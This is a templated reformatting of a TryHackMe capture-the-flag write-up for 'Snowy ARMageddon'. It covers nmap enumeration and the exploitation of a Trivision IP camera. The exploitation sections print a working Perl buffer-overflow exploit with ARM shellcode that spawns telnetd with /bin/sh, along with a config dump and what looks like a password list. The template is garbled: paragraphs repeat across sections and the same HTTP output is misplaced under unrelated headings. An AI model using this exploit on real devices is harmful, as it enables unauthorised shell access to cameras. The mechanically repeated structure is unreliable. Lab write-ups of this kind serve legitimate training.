# Snowy ARMageddon (THM Advent of Cyber '23 Side Quest 1 Difficulty: Insane)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B36FADB46C912EFB`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: 2023_THM_AOC_Side_Quests/Snowy_ARMageddon/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/2023_THM_AOC_Side_Quests/Snowy_ARMageddon/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2023 THM AOC Side Quests
**Difficulty:** 

## Description

If you look at the header image for the challenge you will see several hints. It shows a camera, a leaf, a police badge, and what looks like the memory buffer locations for the challenge to get into this room. The leaf is mongodb. And this was posted in Discord.

## Concept

If you look at the header image for the challenge you will see several hints. It shows a camera, a leaf, a police badge, and what looks like the memory buffer locations for the challenge to get into this room. The leaf is mongodb. And this was posted in Discord.

## Objective

Reproduce the documented solution for Snowy ARMageddon (THM Advent of Cyber '23 Side Quest 1 Difficulty: Insane) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Solution
- Solution (command 2)

## Tools

nmap, burpsuite, curl, netcat, file, hydra, git

## Phases

### enumeration: Enumeration

The first thing I did was run nmap on the IP address. We have several ports to check out. Let's start with the most obvious and go to port 8080 in a browser. Definitely an attack target. Not enough info to get into SSH on 22. Telnet on 23 kicks you right out. Doing a -sV scan on port 50628 gives us "http://nc-227wf-hd-720p:50628/default.asp". With a little googling you find https://www.fracturelabs.com/posts/2016/security-camera-dynamic-analysis/. It looks like port 50628 is an IP security cam.

Documented artifact:
***22/tcp** open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)*  
*| ssh-hostkey:*  
*| 3072 3a:6e:55:8a:7a:b3:2d:ce:16:7b:7b:23:08:76:1b:a1 (RSA)*  
*| 256 dd:43:aa:c1:21:6d:21:16:7b:c4:6a:40:af:d6:93:b4 (ECDSA)*  
*|_ 256 d9:93:b1:8a:17:34:6f:d8:17:5b:af:e8:2c:e0:2f:f5 (ED25519)*  
***23/tcp** open tcpwrapped*  
***8080/tcp** open http Apache httpd 2.4.57 ((Debian))*  
*|_http-title: TryHackMe | Access Forbidden - 403*  
*|_http-server-header: Apache/2.4.57 (Debian)*  
***50628/tcp** open tcpwrapped*  
*Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel*

**Expected:** gives us "http://nc-227wf-hd-720p:50628/default.

### enumeration: Enumeration (command 2)

The first thing I did was run nmap on the IP address. We have several ports to check out. Let's start with the most obvious and go to port 8080 in a browser. Definitely an attack target. Not enough info to get into SSH on 22. Telnet on 23 kicks you right out. Doing a -sV scan on port 50628 gives us "http://nc-227wf-hd-720p:50628/default.asp". With a little googling you find https://www.fracturelabs.com/posts/2016/security-camera-dynamic-analysis/. It looks like port 50628 is an IP security cam.

Documented artifact:
Ports
    22 - 
    23 - 
    8080 - 
    50628 - Trivision NC-227WF HD 720P
      {target_ip} - Internal web cam IP
      / forwards to /en/login.asp
        ENTER button: /form/liveRedirect?lang=en
          forwards to /en/player/mjpeg_vga.asp
        SETTING button /en/main.asp
  http://rh:8080
    /demo/
    /vendor/
      /autoload.php (0KB)
      /composer/ (PHP dependency manager)
        LICENSE
        installed.php (0KB)
        installed.json
          "url":"https://github.com/fabpot",
          "url":"https://github.com/Jean85/pretty-package-versions.git",
          "url":"https://github.com/mongodb/mongo-php-library.git",
          "url":"https://github.com/php-fig/log.git",
          "url":"https://github.com/symfony/polyfill"
          "url":"https://github.com/symfony/polyfill-php80.git",
          "url":"https://github.com/symfony/polyfill-php81.git",
      /mongodb/
        mongodb/mongodb/connect.php
          mongodb://127.0.0.1:27017
      /

**Expected:** gives us "http://nc-227wf-hd-720p:50628/default.

### exploitation: Solution

I ran across this video which describes how to exploit the webcam using buffer overflow and then turn on telnet. From there you can telnet into the webcam. Here is the exploit. Run perl exploit.pl | nc host 50628. After running the exploit code you will see: Now run telnet host 23 and you are inside the cam! Searching through the directories and files I found a username and password in /var/etc/umconfig.txt. In your browser go to http:\\host:50628 Use the login info to login and get the flag for

Documented artifact:
#!/usr/bin/perl

$| = 1;
$libc = 0x40021000;

$shellcode = "\x01\x10\x8f\xe2\x11\xff\x2f\xe1\x0b\x27\x24\x1b\x06\xa1\x08\xa2\x90\x1c\x04\xa3\xcc\x71\x54\x72\x1c\x80\x9c\x70\x16\xb4\x69\x46\x92\x1a\x18\x47\xff\xff\x0f\xeftelnetdX-l/bin/shX";
$buf = "A" x 284;
$buf .= pack("V", $libc + 0x00044684);

$req = "GET /form/liveRedirect?lang=${buf} HTTP/1.0\nHost: B${shellcode}\nUser-Agent: ARM/exploitlab\n\n";
print $req;

**Expected:** HTTP/1.0 302 Redirect
Server: Webs
Date: Wed Dec 31 19:01:15 1969
Pragma: no-cache
Cache-Control: no-cache
Content-Type: text/html
Location: http://B���/�
                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA�V@/player/mjpeg_vga.asp

                This document has moved to a new <a href="http://B���/�
                                                                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

### exploitation: Solution (command 2)

I ran across this video which describes how to exploit the webcam using buffer overflow and then turn on telnet. From there you can telnet into the webcam. Here is the exploit. Run perl exploit.pl | nc host 50628. After running the exploit code you will see: Now run telnet host 23 and you are inside the cam! Searching through the directories and files I found a username and password in /var/etc/umconfig.txt. In your browser go to http:\\host:50628 Use the login info to login and get the flag for

Documented artifact:
TABLE=users  
ROW=0  
**name=admin**  
**password=<REDACTED_SECRET>  
group=administrators prot=0 disable=0

**Expected:** HTTP/1.0 302 Redirect
Server: Webs
Date: Wed Dec 31 19:01:15 1969
Pragma: no-cache
Cache-Control: no-cache
Content-Type: text/html
Location: http://B���/�
                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA�V@/player/mjpeg_vga.asp

                This document has moved to a new <a href="http://B���/�
                                                                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

### exploitation: Solution (command 3)

I ran across this video which describes how to exploit the webcam using buffer overflow and then turn on telnet. From there you can telnet into the webcam. Here is the exploit. Run perl exploit.pl | nc host 50628. After running the exploit code you will see: Now run telnet host 23 and you are inside the cam! Searching through the directories and files I found a username and password in /var/etc/umconfig.txt. In your browser go to http:\\host:50628 Use the login info to login and get the flag for

Documented artifact:
6Ne2HYXUovEIVOEQg2US  
7yIcnHu8HC6QCH1MCfHS  
advEpXUBKt3bZjk3aHLR  
h1y6zpVTOwGYoB95aRnk 
jlXUuZKIeCONQQIe92GZ  
rCwBuLJPNzmRGExQucTC  
tANd8qZ93sFHUBrJhdQj  
uwx395sm4GpVfqQ4dUDI  
E33v0lTuUVa1ct4sSed1  
F6Ymdyzx9C1QeNOcU7FD  
HoHoHacked  
JZwpMOTmDvVYDq3uSb3t  
NlJt6HBZBG3olEphq8gr  
ROpPXouppjXNf2pmmT0Q  
UZbIt6L41BmLeQJF0gAR 
WmLP5OZDiLos16Ie1owB

**Expected:** HTTP/1.0 302 Redirect
Server: Webs
Date: Wed Dec 31 19:01:15 1969
Pragma: no-cache
Cache-Control: no-cache
Content-Type: text/html
Location: http://B���/�
                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA�V@/player/mjpeg_vga.asp

                This document has moved to a new <a href="http://B���/�
                                                                       '����qTr��p�iF�▒▒G���telnetdX-l/bin/shX/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `2023_THM_AOC_Side_Quests/Snowy_ARMageddon/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/2023_THM_AOC_Side_Quests/Snowy_ARMageddon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
